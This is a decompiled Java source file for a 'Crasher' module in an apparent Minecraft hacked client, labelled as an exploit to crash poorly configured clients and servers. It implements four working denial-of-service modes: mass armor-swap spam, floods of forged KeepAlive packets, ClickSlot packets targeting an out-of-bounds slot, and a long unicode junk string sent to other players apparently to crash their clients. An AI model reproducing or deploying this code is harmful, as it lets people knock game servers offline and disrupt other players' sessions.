package net.hachimi.client.impl.module;

import it.unimi.dsi.fastutil.ints.Int2ObjectOpenHashMap;
import net.hachimi.client.api.config.Config;
import net.hachimi.client.api.config.setting.EnumConfig;
import net.hachimi.client.api.enums.ARMORCONSOLEEnum;
import net.hachimi.client.api.enums.COMBATMISCEnum;
import net.hachimi.client.api.module.Toggle;
import net.hachimi.client.impl.event.ClientConnectionChannelRead0Event;
import net.hachimi.client.impl.event.MinecraftClient2TickPreEvent;
import net.hachimi.client.impl.manager.MsgManager;
import net.hachimi.client.impl.manager.SingleplayerManager;
import net.hachimi.client.init.Managers;
import net.hachimi.client.util.HachimiHelper2;
import net.hachimi.eventbus.annotation.EventListener;
import net.hachimi.eventbus.event.StageEvent;
import net.minecraft.client.network.ClientPlayerEntity;
import net.minecraft.client.network.ClientPlayerInteractionManager;
import net.minecraft.client.world.ClientWorld;
import net.minecraft.entity.player.PlayerEntity;
import net.minecraft.item.ArmorItem;
import net.minecraft.item.Item;
import net.minecraft.item.ItemStack;
import net.minecraft.item.Items;
import net.minecraft.network.packet.Packet;
import net.minecraft.network.packet.c2s.common.KeepAliveC2SPacket;
import net.minecraft.network.packet.c2s.play.ClickSlotC2SPacket;
import net.minecraft.network.packet.s2c.common.KeepAliveS2CPacket;
import net.minecraft.network.packet.s2c.play.EntityStatusS2CPacket;
import net.minecraft.screen.slot.SlotActionType;
import net.minecraft.text.Text;
import net.minecraft.util.ActionResult;
import net.minecraft.util.Hand;

public class Crasher extends Toggle {
   Config<ARMORCONSOLEEnum> config1;
   private long longVal;
   private static final String STRING2 = "";

   public Crasher() {
      super("Crasher", "Attempts to crash poorly configured clients/servers", COMBATMISCEnum.EXPLOITS);
      ARMORCONSOLEEnum var23 = ARMORCONSOLEEnum.ARMOR;
      ARMORCONSOLEEnum[] var24 = ARMORCONSOLEEnum.values();
      EnumConfig var15 = new EnumConfig<>("Mode", "The exploit mode to use when crashing", var23, var24);
      Config var12 = this.register(var15);
      this.config1 = var12;
   }

   @EventListener
   public void onMinecraftClient2TickPreEvent(MinecraftClient2TickPreEvent var1) {
      StageEvent.EventStage var12 = var1.getStage();
      StageEvent.EventStage var3 = StageEvent.EventStage.PRE;
      if (var12 == var3) {
         switch ((ARMORCONSOLEEnum)this.config1.getValue()) {
            case ARMOR:
               for (int var85 = 0; var85 < 300; var85++) {
                  Item var37 = MINECRAFTCLIENT.player.getInventory().getStack(38).getItem();
                  Item var54 = Items.AIR;
                  if (var37 != var54) {
                     ClientPlayerInteractionManager var39 = MINECRAFTCLIENT.interactionManager;
                     int var58 = MINECRAFTCLIENT.player.currentScreenHandler.syncId;
                     SlotActionType var76 = SlotActionType.SWAP;
                     ClientPlayerEntity var81 = MINECRAFTCLIENT.player;
                     var39.clickSlot(var58, 6, 0, var76, var81);
                  }

                  if (MINECRAFTCLIENT.player.getMainHandStack().getItem() instanceof ArmorItem) {
                     ClientPlayerInteractionManager var46 = MINECRAFTCLIENT.interactionManager;
                     ClientPlayerEntity var60 = MINECRAFTCLIENT.player;
                     Hand var67 = Hand.MAIN_HAND;
                     ActionResult var47 = var46.interactItem(var60, var67);
                  }
               }
               break;
            case CONSOLE:
               for (int var8 = 0; var8 < 5; var8++) {
                  long var68 = this.longVal;
                  long var77 = var68 + 1L;
                  this.longVal = var77;
                  KeepAliveC2SPacket var20 = new KeepAliveC2SPacket(var68);
                  KeepAliveC2SPacket var9 = var20;

                  try {
                     SingleplayerManager var21 = Managers.singleplayerManager;
                     KeepAliveC2SPacket var49 = var9;
                     var21.setValue612(var49);
                  } catch (Exception var89) {
                     var89.printStackTrace();
                  }
               }
               break;
            case OUT_OF_BOUNDS:
               for (int var84 = 0; var84 < 100; var84++) {
                  Item var64 = MINECRAFTCLIENT.player.getMainHandStack().getItem();
                  ItemStack var26 = new ItemStack(var64);
                  ItemStack var86 = var26;
                  int var75 = MINECRAFTCLIENT.player.currentScreenHandler.getRevision();
                  SlotActionType var82 = SlotActionType.QUICK_MOVE;
                  ItemStack var83 = var86;
                  Int2ObjectOpenHashMap var7 = new Int2ObjectOpenHashMap();
                  ClickSlotC2SPacket var27 = new ClickSlotC2SPacket(0, 69, var75, 1, var82, var83, var7);
                  ClickSlotC2SPacket var87 = var27;

                  try {
                     SingleplayerManager var28 = Managers.singleplayerManager;
                     ClickSlotC2SPacket var51 = var87;
                     var28.setValue612(var51);
                  } catch (Exception var88) {
                     var88.printStackTrace();
                  }
               }

               return;
         }
      }
   }

   @EventListener
   public void onClientConnectionChannelRead0Event(ClientConnectionChannelRead0Event var1) {
      if (MINECRAFTCLIENT.player != null) {
         if (MINECRAFTCLIENT.world != null) {
            Packet var8 = var1.getPacket417();
            if (var8 instanceof KeepAliveS2CPacket) {
               long var51 = ((KeepAliveS2CPacket)var8).getId();
               this.longVal = var51;
            } else if (var1.getPacket417() instanceof EntityStatusS2CPacket var7 && var7.getStatus() == 35) {
               Object var27 = this.config1.getValue();
               ARMORCONSOLEEnum var41 = ARMORCONSOLEEnum.UNICODE;
               if (var27 == var41) {
                  EntityStatusS2CPacket var28 = var7;
                  ClientWorld var43 = MINECRAFTCLIENT.world;
                  if (var28.getEntity(var43) instanceof PlayerEntity var9) {
                     PlayerEntity var34 = var9;
                     ClientPlayerEntity var45 = MINECRAFTCLIENT.player;
                     if (var34 != var45) {
                        MsgManager var35 = Managers.msgManager;
                        Text var47 = var9.getName();
                        if (!var35.method567(var47)) {
                           HachimiHelper2.method1846(
                              var9,
                              "āȁ́Ё\u0601܁ࠁँਁଁก༁ခᄁሁጁᐁᔁᘁᜁ᠁ᤁᨁᬁᰁᴁḁἁ℁∁⌁␁━✁⠁⤁⨁⬁Ⰱⴁ⸁⼁、\u3101㈁㌁㐁㔁㘁㜁㠁㤁㨁㬁㰁㴁㸁㼁䀁䄁䈁䌁䐁䔁䘁䜁䠁䤁䨁䬁䰁䴁丁企倁儁刁匁吁唁嘁圁堁夁威嬁封崁币弁态愁戁持搁攁昁朁栁椁樁欁氁洁渁漁瀁焁爁猁琁甁瘁省码礁稁笁簁紁縁缁老脁舁茁萁蔁蘁蜁蠁褁訁謁谁贁踁輁送鄁鈁錁鐁锁阁霁頁餁騁鬁鰁鴁鸁鼁ꀁꄁꈁꌁꐁꔁꘁ꜁ꠁ꤁ꨁꬁ각괁긁꼁뀁넁눁댁됁딁똁뜁렁뤁먁묁밁봁"
                           );
                        }
                     }
                  }
               }
            }
         }
      }
   }
}
